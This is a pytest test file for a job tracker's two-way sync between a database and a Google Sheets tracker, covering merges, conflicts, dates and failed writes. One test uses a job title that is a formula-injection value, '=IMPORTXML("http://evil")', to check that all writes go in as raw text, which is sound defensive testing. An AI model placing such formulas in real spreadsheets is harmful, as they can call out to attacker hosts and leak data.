"""Two-way sync between the database and your tracker sheet."""

from datetime import datetime, timedelta, timezone

import pytest

from coldbrew import sheets
from coldbrew.db import store
from coldbrew.models import Job
from tests.fake_sheets import FakeSheets

TZ = "America/New_York"
TODAY = "2026-12-03"


# --- The three-way comparison ----------------------------------------------

@pytest.mark.parametrize("base, db, sheet, winner, conflict", [
    ("new", "new", "new", "new", False),            # nothing changed
    ("new", "new", "applied", "applied", False),    # you edited the sheet
    ("new", "applied", "new", "applied", False),    # you used `mark`
    ("new", "applied", "applied", "applied", False),  # same change both places
    ("new", "saved", "applied", "applied", True),   # different changes: sheet wins
])
def test_merge(base, db, sheet, winner, conflict):
    assert sheets.merge(base, db, sheet) == (winner, conflict)


def test_read_rows():
    values = [
        ["12", "2026-12-01", "Acme", "Growth Associate", "NYC", "High", "Growth & Marketing", "https://x", "Applied", "2026-12-02", "hi"],
        ["13", "2026-12-01", "Beta", "Ops"],            # trailing blanks dropped by the API
        ["", "my own row"],                             # yours: ignored
        ["14"] + [""] * 7 + ["Maybe"],                  # not a dropdown option
    ]
    rows = sheets.read_rows(values)
    assert set(rows) == {12, 13, 14}
    assert (rows[12].row, rows[12].status, rows[12].applied_on, rows[12].notes) == (2, "applied", "2026-12-02", "hi")
    assert (rows[13].row, rows[13].status) == (3, "new")
    assert rows[14].row == 5 and not rows[14].known_status


# --- Planning a sync (no Google involved) -----------------------------------

def job(id, **kw):
    return Job(id=id, source="ashby", source_job_id=str(id), company="Acme", title=f"Job {id}",
               url=f"https://x/{id}", digested_at=datetime(2026, 12, 3, 3, tzinfo=timezone.utc), **kw)


def row(n, status="new", applied_on="", notes=""):
    return sheets.SheetRow(n, status, applied_on, notes)


def test_new_job_becomes_a_row_with_local_date():
    plan = sheets.plan_sync([job(1, ai_fit="high", ai_track="Operations")], {}, TZ, TODAY)
    # 03:00 UTC on Dec 3 is still Dec 2 in New York.
    assert plan.new_rows == [["1", "2026-12-02", "Acme", "Job 1", "", "High", "Operations", "https://x/1", "New", "", ""]]
    assert plan.synced == [(1, "new", "")]


def test_sheet_edit_comes_back_and_fills_applied_date():
    plan = sheets.plan_sync([job(1, sheet_status="new")], {1: row(2, "applied", notes="referred")}, TZ, TODAY)
    assert plan.db_updates == [(1, "applied", "referred")]
    assert plan.cell_updates == [(2, ["Applied", TODAY, "referred"])]   # Coldbrew adds the date
    assert not plan.conflicts


def test_mark_goes_to_sheet():
    j = job(1, status="interviewing", applied_at="2026-11-20", sheet_status="applied")
    plan = sheets.plan_sync([j], {1: row(2, "applied", "2026-11-20")}, TZ, TODAY)
    assert plan.db_updates == []
    assert plan.cell_updates == [(2, ["Interviewing", "2026-11-20", ""])]


def test_conflict_sheet_wins():
    j = job(1, status="saved", sheet_status="new")
    plan = sheets.plan_sync([j], {1: row(2, "not interested")}, TZ, TODAY)
    assert plan.db_updates == [(1, "not interested", "")]
    assert len(plan.conflicts) == 1


def test_unchanged_does_nothing():
    j = job(1, status="applied", applied_at="2026-11-20", notes="x", sheet_status="applied", sheet_notes="x")
    plan = sheets.plan_sync([j], {1: row(2, "applied", "2026-11-20", "x")}, TZ, TODAY)
    assert (plan.db_updates, plan.cell_updates, plan.new_rows) == ([], [], [])


def test_deleted_row_is_not_added_back():
    plan = sheets.plan_sync([job(1, sheet_status="new")], {}, TZ, TODAY)
    assert plan.new_rows == [] and plan.deleted == 1


def test_unknown_status_is_ignored_with_warning():
    j = job(1, status="saved", sheet_status="saved")
    bad = sheets.SheetRow(2, "Maybe", "", "", known_status=False)
    plan = sheets.plan_sync([j], {1: bad}, TZ, TODAY)
    assert plan.db_updates == [] and plan.warnings
    assert plan.cell_updates == [(2, ["Saved", "", ""])]   # puts the real value back


# --- A whole sync against the fake sheet ------------------------------------

@pytest.fixture
def conn(tmp_path):
    return store.connect(tmp_path / "test.db")


def add(conn, n, days_ago=0, title=None):
    j = Job(source="ashby", source_job_id=str(n), company=f"Co {n}", title=title or f"Job {n}",
            url=f"https://example.com/{n}")
    job_id = store.save_jobs(conn, [j])[0][0].id
    when = (datetime.now(timezone.utc) - timedelta(days=days_ago)).isoformat()
    with conn:
        conn.execute("UPDATE jobs SET digested_at = ?, ai_fit = 'high', ai_track = 'Operations' WHERE id = ?", (when, job_id))
    return job_id


def test_full_round_trip(conn):
    fake = FakeSheets()
    sheet_id, url = sheets.create_tracker(fake, "Coldbrew Job Tracker")
    assert fake.grid[0] == sheets.HEADERS and sheet_id == "sheet-123"
    dropdown = fake.requests[0]["setDataValidation"]["rule"]["condition"]
    assert dropdown["type"] == "ONE_OF_LIST" and {"userEnteredValue": "Not interested"} in dropdown["values"]

    old, new = add(conn, 1, days_ago=2), add(conn, 2, title="=IMPORTXML(\"http://evil\")")
    plan = sheets.sync(conn, fake, sheet_id, TZ)
    assert len(plan.new_rows) == 2
    assert [r[0] for r in fake.rows()] == [str(new), str(old)]        # newest at the top
    assert fake.row_for(new)[3] == '=IMPORTXML("http://evil")'        # stored as text...
    assert set(fake.input_modes) == {"RAW"}                           # ...because every write is RAW

    # You mark one job applied in the sheet, and the other with `mark`.
    fake.row_for(old)[8] = "Applied"
    store.set_status(conn, new, "saved", "ask Sam")
    sheets.sync(conn, fake, sheet_id, TZ)
    assert store.get_job(conn, old).status == "applied" and store.get_job(conn, old).applied_at
    assert fake.row_for(old)[9] == store.get_job(conn, old).applied_at   # date filled in the sheet
    assert fake.row_for(new)[8:] == ["Saved", "", "ask Sam"]

    # A third sync with no changes writes nothing.
    calls = fake.calls
    plan = sheets.sync(conn, fake, sheet_id, TZ)
    assert (plan.cell_updates, plan.new_rows, plan.db_updates) == ([], [], [])
    assert fake.calls == calls + 1   # just the one read


def test_failed_write_changes_nothing_in_db(conn):
    fake = FakeSheets()
    sheets.create_tracker(fake, "T")
    job_id = add(conn, 1)

    def broken(*args, **kwargs):
        raise RuntimeError("Sheets is down")
    fake.batchUpdate = broken
    with pytest.raises(RuntimeError):
        sheets.sync(conn, fake, "sheet-123", TZ)
    assert store.get_job(conn, job_id).sheet_status is None   # not marked as synced: retried next time


def test_set_status_only_dates_real_changes(conn):
    job_id = add(conn, 1)
    store.set_status(conn, job_id, "applied", today=TODAY)
    first = conn.execute("SELECT status_changed_at, applied_at FROM jobs WHERE id = ?", (job_id,)).fetchone()
    store.set_status(conn, job_id, "applied", "new note", today="2026-12-09")
    second = conn.execute("SELECT status_changed_at, applied_at, notes FROM jobs WHERE id = ?", (job_id,)).fetchone()
    assert second["status_changed_at"] == first["status_changed_at"]   # notes-only edit
    assert second["applied_at"] == TODAY and second["notes"] == "new note"
    with pytest.raises(ValueError):
        store.set_status(conn, job_id, "ghosted")
